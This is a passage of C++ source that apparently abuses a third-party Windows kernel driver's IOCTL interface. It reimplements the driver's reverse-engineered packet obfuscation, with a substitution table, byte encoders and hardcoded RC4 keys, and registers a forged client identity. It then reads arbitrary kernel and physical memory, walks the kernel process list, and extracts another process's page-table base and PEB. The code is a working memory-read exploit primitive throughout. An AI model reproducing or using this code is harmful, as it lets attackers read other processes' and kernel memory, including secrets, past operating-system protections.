        constexpr std::uint64_t directoryTableBaseOffset = 0x28;
        constexpr std::uint64_t pebOffset = 0x550;
        const DWORD self = GetCurrentProcessId();
        ProcessRecord record{};
        NTSTATUS status = query(self, record);
        if (!NT_SUCCESS(status)) return status;
        if (record.eprocess < 0xFFFF800000000000ull ||
            record.eprocess > std::numeric_limits<std::uint64_t>::max() - 0x1000)
            return STATUS_DATA_ERROR;
        std::uint64_t targetEprocess = record.eprocess;
        if (pid_ != self) {
            status = findProcessInList(record.eprocess, pid_, targetEprocess);
            if (!NT_SUCCESS(status)) return status;
        }
        if (targetEprocess > UINT64_MAX - directoryTableBaseOffset)
            return STATUS_DATA_ERROR;
        status = kernelQword(targetEprocess + directoryTableBaseOffset, cr3_);
        if (!NT_SUCCESS(status)) return status;
        cr3_ &= ~0xfffull;
        if (!cr3_) return STATUS_DATA_ERROR;
        if (pid_ == self) {
            peb_ = record.peb;
            return STATUS_SUCCESS;
        }
        return kernelQword(targetEprocess + pebOffset, peb_);
    }

    struct ProcessRecord {
        std::uint32_t signature = 0;
        DWORD pid = 0;
        std::uint64_t cr3 = 0;
        std::uint64_t eprocess = 0;
        std::uint64_t peb = 0;
    };

    NTSTATUS processListOffset(std::uint64_t selfEprocess, std::uint32_t& pidOffset) {
        pidOffset = 0;
        // In supported layouts the PID field immediately precedes the list links.
        // Check both list directions before accepting a candidate offset.
        for (std::uint32_t offset = 0x100; offset <= 0x7e8; offset += 8) {
            std::uint64_t pid = 0;
            NTSTATUS status = kernelQword(selfEprocess + offset, pid);
            if (!NT_SUCCESS(status)) return status;
            if (pid != GetCurrentProcessId()) continue;
            const std::uint64_t selfLink = selfEprocess + offset + 8;
            std::uint64_t next = 0, previous = 0, nextBack = 0, previousNext = 0;
            status = kernelQword(selfLink, next);
            if (!NT_SUCCESS(status)) return status;
            status = kernelQword(selfLink + 8, previous);
            if (!NT_SUCCESS(status)) return status;
            if (!validListLink(next, offset + 8) ||
                !validListLink(previous, offset + 8)) continue;
            status = kernelQword(next + 8, nextBack);
            if (!NT_SUCCESS(status)) return status;
            status = kernelQword(previous, previousNext);
            if (!NT_SUCCESS(status)) return status;
            if (nextBack != selfLink || previousNext != selfLink) continue;
            std::uint64_t neighborPid = 0;
            status = kernelQword(next - 8, neighborPid);
            if (!NT_SUCCESS(status)) return status;
            if (neighborPid > MAXDWORD) continue;
            pidOffset = offset;
            return STATUS_SUCCESS;
        }
        return STATUS_NOT_FOUND;
    }

    static bool validListLink(std::uint64_t link, std::uint32_t offset) noexcept {
        return (link & 7) == 0 && link >= 0xFFFF800000000000ull + offset &&
            link <= UINT64_MAX - 16;
    }

    NTSTATUS findProcessInList(std::uint64_t selfEprocess, DWORD targetPid,
                           std::uint64_t& targetEprocess) {
        std::uint32_t pidOffset = 0;
        NTSTATUS status = processListOffset(selfEprocess, pidOffset);
        if (!NT_SUCCESS(status)) return status;
        const std::uint32_t linksOffset = pidOffset + 8;
        if (selfEprocess > UINT64_MAX - linksOffset)
            return STATUS_INVALID_ADDRESS;
        const std::uint64_t head = selfEprocess + linksOffset;
        std::uint64_t current = head;
        for (unsigned index = 0; index < 65536; ++index) {
            std::uint64_t next = 0;
            status = kernelQword(current, next);
            if (!NT_SUCCESS(status)) return status;
            if (next == head) return STATUS_NOT_FOUND;
            if (!validListLink(next, linksOffset))
                return STATUS_DATA_ERROR;
            std::uint64_t backlink = 0;
            status = kernelQword(next + 8, backlink);
            if (!NT_SUCCESS(status)) return status;
            if (backlink != current)
                return STATUS_DATA_ERROR;
            const std::uint64_t process = next - linksOffset;
            std::uint64_t pid = 0;
            status = kernelQword(process + pidOffset, pid);
            if (!NT_SUCCESS(status)) return status;
            if (pid == targetPid) {
                targetEprocess = process;
                return STATUS_SUCCESS;
            }
            current = next;
        }
        return STATUS_DATA_ERROR;
    }

    static constexpr DWORD kManagementIoctl = 0x222824;
    static constexpr DWORD kBusinessIoctl = 0x222834;
    static constexpr std::uint32_t kVersion = 0x013500CA;
    static constexpr std::uint32_t kTicketVersion = 0x013500CE;
    static constexpr std::uint32_t kBootstrapDriver = 0x63AE442E;
    static constexpr std::uint32_t kInitializeTickets = 0x63AE4443;
    static constexpr std::uint32_t kEnableProcessNotifications = 0x63AE4432;
    static constexpr std::uint32_t kInitializeClients = 0x63AE443C;
    static constexpr std::uint32_t kRegisterClient = 0x63AE443D;
    static constexpr std::uint32_t kRegisterIdentity = 0x623782AD;
    static constexpr std::uint32_t kQueryProcess = 0x623782AF;
    static constexpr std::uint32_t kReadMemory = 0x623782B8;
    static constexpr std::uint32_t kReadPhysicalMemory = 0x623782CC;
    static constexpr std::uint32_t kReadPhysicalVersion = 0x0135282E;
    static constexpr std::uint64_t kPrime = 0xDC6A2367ull;

    // Companion client byte_100DBE00; inverse of driver byte_140046660.
    static constexpr std::array<std::uint8_t, 256> kSubstitution = {
        0xc1,0xaf,0xab,0x01,0x8e,0x7c,0x36,0x68,0x40,0xad,0x76,0xc7,0x13,0x48,0xd3,0x8d,
        0xf3,0xfb,0x34,0xce,0x1d,0x73,0xd2,0xd9,0x49,0x9f,0xb6,0x3c,0x45,0xb3,0x41,0x3f,
        0xda,0xfc,0xc4,0x5d,0x88,0x33,0x07,0x27,0x0f,0x66,0x17,0x7d,0x82,0x11,0x4e,0xb1,
        0x5a,0xeb,0xe7,0x9e,0xd7,0xa4,0x95,0x63,0x3e,0xe5,0x9d,0xcc,0xba,0xf0,0xd5,0xbb,
        0x77,0x23,0x1b,0xc0,0xff,0x37,0xd1,0x04,0x89,0xd8,0x3a,0x51,0x78,0x29,0x6f,0x26,
        0x52,0xc3,0x58,0x2c,0x0d,0x84,0x43,0xd6,0x85,0x3b,0xe6,0xbd,0x6c,0x4b,0x53,0x71,
        0x4f,0x10,0x99,0xaa,0x65,0xa9,0x22,0x7f,0xa0,0x1f,0x93,0x7e,0xe1,0xf7,0xde,0xb5,
        0x67,0x38,0x86,0x74,0x08,0xfe,0xc2,0xb4,0xb7,0xbf,0x4d,0xa7,0x0e,0x30,0x2f,0x09,
        0xe3,0x18,0xec,0x2e,0xd4,0x7b,0x55,0x59,0xc6,0x57,0x72,0x2d,0x54,0x50,0xa6,0xf9,
        0x35,0x61,0x4a,0xf4,0x5c,0x4c,0x6d,0xb8,0x8f,0xef,0x9c,0x97,0x19,0xdb,0xcb,0xe2,
        0xdc,0x64,0x1a,0x83,0x90,0x2b,0x94,0x14,0xdf,0x87,0x81,0x15,0xbe,0xe9,0x3d,0x69,
        0x00,0x25,0x1e,0x42,0xc9,0xf8,0x0c,0x1c,0xca,0x21,0xdd,0x20,0xa5,0x6a,0xee,0x79,
        0x16,0x05,0x28,0x31,0xbc,0x46,0xe0,0xea,0xed,0x02,0x5f,0xae,0x75,0xa8,0xf2,0x60,
        0x92,0xc5,0x39,0x12,0xc8,0x80,0xd0,0xcd,0x24,0x6e,0x32,0x8b,0xf5,0xcf,0x06,0x6b,
        0x2a,0x5e,0xa3,0x70,0xe8,0x8a,0x56,0xfd,0x7a,0x62,0xb2,0x96,0x44,0xf6,0xe4,0xac,
        0x8c,0x47,0x0b,0x91,0xa2,0xfa,0xb0,0x0a,0x9a,0x98,0xb9,0xa1,0xf1,0x03,0x9b,0x5b
    };

    static std::uint32_t read32(const std::uint8_t* p, std::size_t offset) {
        std::uint32_t value;
        std::memcpy(&value, p + offset, sizeof(value));
        return value;
    }
    static std::uint64_t read64(const std::uint8_t* p, std::size_t offset) {
        std::uint64_t value;
        std::memcpy(&value, p + offset, sizeof(value));
        return value;
    }
    static void write32(std::uint8_t* p, std::size_t offset, std::uint32_t value) {
        std::memcpy(p + offset, &value, sizeof(value));
    }
    static void write64(std::uint8_t* p, std::size_t offset, std::uint64_t value) {
        std::memcpy(p + offset, &value, sizeof(value));
    }
    static std::uint8_t rotl(std::uint8_t value, unsigned shift) {
        shift &= 7;
        return static_cast<std::uint8_t>((value << shift) | (value >> ((8 - shift) & 7)));
    }
    static std::uint8_t reverseBits(std::uint8_t value) {
        value = static_cast<std::uint8_t>(((value & 0x55) << 1) | ((value & 0xaa) >> 1));
        value = static_cast<std::uint8_t>(((value & 0x33) << 2) | ((value & 0xcc) >> 2));
        return static_cast<std::uint8_t>((value << 4) | (value >> 4));
    }
    static std::uint8_t swapAdjacent(std::uint8_t value) {
        return static_cast<std::uint8_t>(((value & 0x55) << 1) | ((value & 0xaa) >> 1));
    }
    static void rc4(std::uint8_t* data, std::size_t length, const std::uint8_t* key, std::size_t keyLength) {
        std::array<std::uint8_t, 256> state{};
        for (std::size_t n = 0; n < state.size(); ++n) state[n] = static_cast<std::uint8_t>(n);
        std::uint8_t j = 0;
        for (unsigned n = 0; n < 256; ++n) {
            j = static_cast<std::uint8_t>(j + state[n] + key[n % keyLength]);
            std::swap(state[n], state[j]);
        }
        std::uint8_t i = 0;
        j = 0;
        for (std::size_t n = 0; n < length; ++n) {
            i = static_cast<std::uint8_t>(i + 1);
            j = static_cast<std::uint8_t>(j + state[i]);
            std::swap(state[i], state[j]);
            data[n] ^= state[static_cast<std::uint8_t>(state[i] + state[j])];
        }
    }

    NTSTATUS send(DWORD ioctl, const std::uint8_t* input, DWORD inputLength,
              std::vector<std::uint8_t>& output, std::uint32_t* driverResult = nullptr,
              ULONG_PTR* information = nullptr) {
        if (driverResult) *driverResult = 0;
        if (information) *information = 0;
        if (!handle_) return STATUS_INVALID_HANDLE;
        IO_STATUS_BLOCK io{};
        NTSTATUS status = NtDeviceIoControlFile(handle_, nullptr, nullptr, nullptr, &io,
            ioctl, const_cast<std::uint8_t*>(input), inputLength,
            output.data(), static_cast<ULONG>(output.size()));
        if (status == STATUS_PENDING) {
            status = NtWaitForSingleObject(handle_, FALSE, nullptr);
            if (NT_SUCCESS(status)) status = io.Status;
        }
        if (!NT_SUCCESS(status)) return status;
        if (io.Information < 48 || io.Information > output.size() ||
            read32(output.data(), 0) != 0x01343BEB ||
            read32(output.data(), 4) != 48) return STATUS_DATA_ERROR;
        if (information) *information = io.Information;
        const std::uint32_t result = read32(output.data(), 8);
        if (driverResult) *driverResult = result;
        return result == 0 ? STATUS_SUCCESS : STATUS_UNSUCCESSFUL;
    }

    NTSTATUS management(std::uint32_t operation, const std::uint8_t* body, std::size_t bodyLength,
                        std::uint32_t* driverResult = nullptr) {
        std::array<std::uint8_t, 588> packet{};
        std::vector<std::uint8_t> plain(32 + bodyLength + 4, 0);
        write32(plain.data(), 0, operation);
        write32(plain.data(), 4, operation == kInitializeTickets ? kTicketVersion : kVersion);
        write32(plain.data(), 16, GetCurrentProcessId());
        write32(plain.data(), 20, GetCurrentThreadId());
        write32(plain.data(), 24, GetTickCount());
        if (bodyLength) std::memcpy(plain.data() + 32, body, bodyLength);
        constexpr std::uint32_t seed = 1;
        std::uint64_t state = static_cast<std::uint32_t>(seed * plain.size()) % kPrime;
        write32(packet.data(), 36, static_cast<std::uint32_t>(plain.size()));
        write32(packet.data(), 552, seed);
        write32(packet.data(), 584, 0);
        for (std::size_t n = 0; n < plain.size(); n += 4) {
            const std::uint32_t original = read32(plain.data(), n);
            const std::uint32_t encoded = original ^ static_cast<std::uint32_t>(state);
            write32(packet.data(), 40 + n, encoded);
            const std::uint64_t next = (static_cast<std::uint64_t>(original) + encoded) % kPrime;
            state = next * next % kPrime;
        }
        std::vector<std::uint8_t> response(64, 0);
        return send(kManagementIoctl, packet.data(), static_cast<DWORD>(packet.size()), response, driverResult);
    }

    static void encodeProcessBody(std::uint8_t* body, std::size_t length) {
        for (std::size_t n = 0; n < length; ++n) {
            const auto shift = static_cast<unsigned>(5 * n * length) & 7u;
            body[n] = static_cast<std::uint8_t>(reverseBits(rotl(kSubstitution[body[n]], shift))
                + 51u * n * length);
        }
    }
    static void encodeMemoryBody(std::uint8_t* body, std::size_t length) {
        for (std::size_t n = 0; n < length; ++n) {
            std::uint8_t value = kSubstitution[kSubstitution[body[n]]];
            value = swapAdjacent(rotl(static_cast<std::uint8_t>(~value), 4));
            value = static_cast<std::uint8_t>(value - 27u * n * length);
            body[n] = kSubstitution[swapAdjacent(value)];
        }
    }
    static void encodePhysicalBody(std::uint8_t* body, std::size_t length) {
        for (std::size_t n = 0; n < length; ++n) {
            const std::uint8_t position = static_cast<std::uint8_t>(n * length);
            const std::uint8_t negative = static_cast<std::uint8_t>(0u - position);
            std::uint8_t value = kSubstitution[rotl(body[n], 4)];
            value = static_cast<std::uint8_t>(rotl(value, negative & 7u) ^ negative);
            value = swapAdjacent(rotl(value, position & 7u));
            body[n] = static_cast<std::uint8_t>(value + 53u * n * length);
        }
    }

    NTSTATUS business(std::uint32_t operation, std::vector<std::uint8_t> body,
                  std::vector<std::uint8_t>& result) {
        if (!handle_) return STATUS_INVALID_HANDLE;
        if (!registered_) return STATUS_DEVICE_NOT_READY;
        if (operation != kRegisterIdentity && token_ == 0) return STATUS_DEVICE_NOT_READY;
        if (operation == kQueryProcess) encodeProcessBody(body.data(), body.size());
        else if (operation == kReadMemory) encodeMemoryBody(body.data(), body.size());
        else if (operation == kReadPhysicalMemory) encodePhysicalBody(body.data(), body.size());
        else if (operation == kRegisterIdentity) AdvtToken::encode(body);
        else return STATUS_INVALID_PARAMETER;

        std::vector<std::uint8_t> packet(120 + body.size(), 0);
        write32(packet.data(), 0, 0x81F7C9D5);
        write32(packet.data(), 4, 2);
        write32(packet.data(), 84, 0x7A036B55);
        constexpr std::array<std::uint8_t, 52> headerKey = {
            0x57,0x48,0x83,0xec,0x20,0x49,0x8b,0xf8,0x8b,0xda,0x48,0xaa,0x55,0xaa,0x55,0xbc,
            0xde,0xf0,0x12,0x34,0x5c,0x24,0x9a,0xbc,0xde,0x74,0xff,0xff,0xeb,0x05,0xfe,0xdc,
            0xba,0x98,0x76,0x54,0x32,0x10,0xfe,0xdc,0x48,0x8b,0xf1,0x85,0xd2,0x74,0x0c,0x83,
            0xfa,0x03,0x85,0x62
        };
        rc4(packet.data(), 88, headerKey.data(), headerKey.size());
        write32(packet.data(), 88, operation);
        write32(packet.data(), 92, operation == kReadPhysicalMemory ? kReadPhysicalVersion : kVersion);
        write32(packet.data(), 104, GetCurrentProcessId());
        write32(packet.data(), 108, GetCurrentThreadId());
        write64(packet.data(), 112, GetTickCount64());
        if (!body.empty()) std::memcpy(packet.data() + 120, body.data(), body.size());

        constexpr std::array<std::uint32_t, 8> keyWords = {
            783187537u, static_cast<std::uint32_t>(-1133767178),
            static_cast<std::uint32_t>(-1984560522), static_cast<std::uint32_t>(-1379854485),
            static_cast<std::uint32_t>(-392864857), static_cast<std::uint32_t>(-1092104318),
            591296250u, static_cast<std::uint32_t>(-1378400162)
        };
        std::array<std::uint8_t, 32> bodyKey{};
        std::memcpy(bodyKey.data(), keyWords.data(), bodyKey.size());
        for (std::size_t n = 0; n < bodyKey.size(); ++n)
            bodyKey[n] = static_cast<std::uint8_t>((n ^ static_cast<std::uint8_t>(~bodyKey[n])) + 5);
        rc4(packet.data() + 88, packet.size() - 88, bodyKey.data(), bodyKey.size());

        std::vector<std::uint8_t> response(48 + result.size(), 0);
        ULONG_PTR information = 0;
        const NTSTATUS status = send(kBusinessIoctl, packet.data(),
                                     static_cast<DWORD>(packet.size()), response, nullptr,
                                     &information);
        if (!NT_SUCCESS(status)) return status;
        const std::uint64_t length = read64(response.data(), 16);
        const std::uint64_t returned = information - 48;
        if (length != result.size() && returned != result.size()) return STATUS_DATA_ERROR;
        if (!result.empty()) std::memcpy(result.data(), response.data() + 48, result.size());
        return STATUS_SUCCESS;
    }

    NTSTATUS registerIdentity() {
        std::vector<std::uint8_t> body;
        NTSTATUS status = AdvtToken::build(GetCurrentProcessId(), body);
        if (!NT_SUCCESS(status)) return status;
        std::vector<std::uint8_t> response(sizeof(token_), 0);
        status = business(kRegisterIdentity, std::move(body), response);
        if (!NT_SUCCESS(status)) return status;
        token_ = read64(response.data(), 0);
        return token_ != 0 ? STATUS_SUCCESS : STATUS_DATA_ERROR;
    }

    NTSTATUS query(DWORD pid, ProcessRecord& record) {
        std::vector<std::uint8_t> body(48, 0);
        write64(body.data(), 0, token_);
        write64(body.data(), 16, pid);
        std::vector<std::uint8_t> response(625, 0);
        const NTSTATUS status = business(kQueryProcess, std::move(body), response);
        if (!NT_SUCCESS(status)) return status;
        record.signature = read32(response.data(), 0);
        record.pid = read32(response.data(), 4);
        record.cr3 = read64(response.data(), 8);
        record.eprocess = read64(response.data(), 16);
        record.peb = read64(response.data(), 24);
        return record.signature == 20221013 && record.pid == pid
            ? STATUS_SUCCESS : STATUS_DATA_ERROR;
    }

    NTSTATUS kernelQword(std::uint64_t address, std::uint64_t& value) {
        std::vector<std::uint8_t> body(56, 0);
        write64(body.data(), 0, token_);
        write64(body.data(), 8, address);
        write64(body.data(), 16, sizeof(value));
        std::vector<std::uint8_t> response(sizeof(value), 0);
        const NTSTATUS status = business(kReadMemory, std::move(body), response);
        if (!NT_SUCCESS(status)) return status;
        value = read64(response.data(), 0);
        return STATUS_SUCCESS;
    }

    NTSTATUS physical(std::uint64_t physicalAddress, void* output, std::size_t length) {
        if (!output || length == 0 ||
            length > PageTableWalker::kPageSize - (physicalAddress & 0xfff))
            return STATUS_INVALID_PARAMETER;
        std::vector<std::uint8_t> body(56, 0);
        write64(body.data(), 0, token_);
        write32(body.data(), 8, 48);     // Request structure size.
        const bool section = readMethod_ == PhysicalReadMethod::PhysicalMemorySection;
        write32(body.data(), 12, section ? 3 : 2);
        write32(body.data(), 16, 1);     // Physical address input.
        write32(body.data(), 20, 1);     // Read operation.
        write32(body.data(), 24, section ? 1 : 0); // Check RAM ranges for the section backend.
        write32(body.data(), 28, static_cast<std::uint32_t>(length));
        write64(body.data(), 40, physicalAddress);
        std::vector<std::uint8_t> response(length + 8, 0);
        const NTSTATUS status = business(kReadPhysicalMemory, std::move(body), response);
        if (!NT_SUCCESS(status)) return status;
        if (read32(response.data(), 0) != length) return STATUS_DATA_ERROR;
        std::memcpy(output, response.data() + 8, length);
        return STATUS_SUCCESS;
    }

    HANDLE handle_ = nullptr;
    bool registered_ = false;
    std::uint64_t token_ = 0;
    DWORD pid_ = 0;
    PhysicalReadMethod readMethod_ = PhysicalReadMethod::MmCopyMemory;
    std::uint64_t cr3_ = 0;
    std::uint64_t peb_ = 0;
};
